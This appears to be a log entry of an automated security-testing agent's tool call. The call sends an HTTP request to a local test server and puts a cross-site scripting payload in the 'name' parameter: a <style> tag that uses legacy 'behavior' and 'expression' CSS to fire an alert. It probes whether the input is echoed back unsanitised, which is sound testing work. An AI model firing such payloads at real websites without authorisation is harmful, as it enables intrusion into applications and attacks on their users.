# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证\u003cstyle\u003e内behavior/expression是否在响应中保留并可能被旧引擎执行","directly_call_identifier":"probe_style_behavior_css_injection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"XSS","method":"GET","query-params":"name=\u003cstyle\u003ebody{behavior:url(xss.htc);color:expression(alert('XSS'))}\u003c/style\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"test_style_tag_execution","op":"done"},{"content":"验证\u003cstyle\u003e内behavior/expression CSS注入是否被服务端保留并在响应中回显","id":"probe_style_behavior_expression","op":"add"}]}
```

